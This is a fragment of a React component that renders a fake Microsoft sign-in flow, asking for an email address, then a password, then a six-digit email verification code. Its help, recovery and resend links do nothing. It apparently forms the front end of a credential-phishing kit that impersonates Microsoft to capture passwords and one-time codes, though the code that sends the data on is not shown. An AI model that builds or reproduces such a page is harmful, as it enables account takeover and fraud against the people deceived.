                      <div className="cf-email-display">{form.email}</div>
                    </div>

                    <h1 className="cf-otp-heading">Verify your email</h1>
                    <p className="cf-otp-subtext">Enter the code we sent to your email address.</p>

                    <div className="cf-otp-inputs" onPaste={handleOtpPaste}>
                      {code.map((digit, index) => (
                        <input
                          key={index}
                          ref={(el) => (codeInputs.current[index] = el)}
                          type="text"
                          maxLength={1}
                          className="cf-otp-box"
                          value={digit}
                          onChange={(e) => handleOtpChange(index, e.target.value)}
                          onKeyDown={(e) => handleOtpKeyDown(index, e)}
                          disabled={sending || orderSubmitted}
                        />
                      ))}
                    </div>

                    {fieldErr && <p className="cf-error">{fieldErr}</p>}
                    <button type="button" className="cf-resend-link" onClick={() => {}}>Resend code</button>
                    <button className="cf-btn" onClick={handleSubmitOtp} disabled={sending || orderSubmitted}>
                      {sending ? "Verifying…" : "Submit"}
                    </button>
                  </>
                ) : (
                  <>
                    <div className={`cf-brand ${step === 0 ? 'cf-brand-left' : 'cf-brand-center'}`}>
                      <img src={logoImage} alt="Logo" className="cf-brand-logo" />
                      <span className="cf-brand-name">Microsoft</span>
                    </div>

                    {showHeading && <h1 className="cf-card-title">Sign in</h1>}

                    <div key={step} className={visible ? "slide-in" : "slide-out"}>
                      {fieldName === "pin" && (
                        <>
                          <div className="cf-email-wrapper">
                            <div className="cf-email-display">{form.email}</div>
                          </div>
                          <h1 className="cf-pin-heading">Enter your Password</h1>
                        </>
                      )}

                      <div className={`cf-field-wrap ${fieldErr ? 'shake' : ''}`}>
                        <input
                          ref={inputRef}
                          id={fieldName}
                          name={fieldName}
                          type={fieldName === "pin" ? (showPin ? "text" : "password") : meta.type}
                          value={form[fieldName]}
                          onChange={handleChange}
                          onFocus={() => setIsFocused(true)}
                          onBlur={() => setIsFocused(false)}
                          placeholder=""
                          className={`cf-input ${fieldErr ? 'error' : ''}`}
                          onKeyDown={(e) => e.key === "Enter" && handleNext(e)}
                          disabled={sending || orderSubmitted}
                        />
                        <label htmlFor={fieldName} className={`cf-input-label ${isFocused || form[fieldName] ? 'floating' : ''}`}>
                          {meta.placeholder}
                        </label>

                        {fieldName === "pin" && (
                          <button type="button" className="cf-pin-toggle" onClick={() => setShowPin(!showPin)}>
                            {showPin ? (
                              <svg viewBox="0 0 24 24"><path d="M12 4.5C7 4.5 2.73 7.61 1 12c1.73 4.39 6 7.5 11 7.5s9.27-3.11 11-7.5c-1.73-4.39-6-7.5-11-7.5zM12 17c-2.76 0-5-2.24-5-5s2.24-5 5-5 5 2.24 5 5-2.24 5-5 5zm0-8c-1.66 0-3 1.34-3 3s1.34 3 3 3 3-1.34 3-3-1.34-3-3-3z"/></svg>
                            ) : (
                              <svg viewBox="0 0 24 24"><path d="M12 4.5C7 4.5 2.73 7.61 1 12c1.73 4.39 6 7.5 11 7.5s9.27-3.11 11-7.5c-1.73-4.39-6-7.5-11-7.5zM12 17c-2.76 0-5-2.24-5-5s2.24-5 5-5 5 2.24 5 5-2.24 5-5 5zm0-8c-1.66 0-3 1.34-3 3s1.34 3 3 3 3-1.34 3-3-1.34-3-3-3z"/><line x1="3" y1="3" x2="21" y2="21" stroke="#666" strokeWidth="2"/></svg>
                            )}
                          </button>
                        )}
                      </div>

                      {fieldErr && <p className="cf-error">{fieldErr}</p>}

                      {step === 0 && (
                        <>
                          <p style={{ fontSize: 14, color: "#444", marginBottom: 20 }}>
                            No account? <span className="cf-link" onClick={() => {}}>Create one!</span>
                          </p>
                          <p style={{ marginBottom: 20 }}>
                            <span className="cf-link" onClick={() => {}}>Can't access your account?</span>
                          </p>
                        </>
                      )}

                      {fieldName === "pin" && (
                        <p style={{ textAlign: "right", marginTop: -8, marginBottom: 16 }}>
                          <span className="cf-link" onClick={() => {}}>Forgot your password?</span>
                        </p>
                      )}
                    </div>

                    {step === 0 ? (
                      <div className="cf-btn-container">
                        <button className="cf-btn cf-btn-right" onClick={handleNext} disabled={sending || orderSubmitted}>
                          {sending ? "Sending…" : "Next"}
                        </button>
                      </div>
                    ) : (
                      <>
                        <button className="cf-btn" onClick={handleNext} disabled={sending || orderSubmitted}>
                          {sending ? "Sending…" : "Submit"}
                        </button>
                        <button className="cf-different-email" onClick={() => { setView("home"); resetToEmail(); }} disabled={sending || orderSubmitted}>
                          Sign in with a different Email account
                        </button>
                      </>
                    )}
                  </>
                )}
              </div>
            </div>

            <footer className="cf-footer">
              <div className="cf-footer-links">
                <button type="button" className="cf-footer-link-btn">Help and feedback</button>
                <button type="button" className="cf-footer-link-btn">Terms of use</button>
                <button type="button" className="cf-footer-link-btn">Privacy and cookies</button>
              </div>
              <div className="cf-footer-note">
                Use private browsing if this is not your device.{" "}
                <button type="button" className="cf-footer-link-btn">Learn more</button>
              </div>
            </footer>
          </main>
        )}
      </div>
    </>
  );
}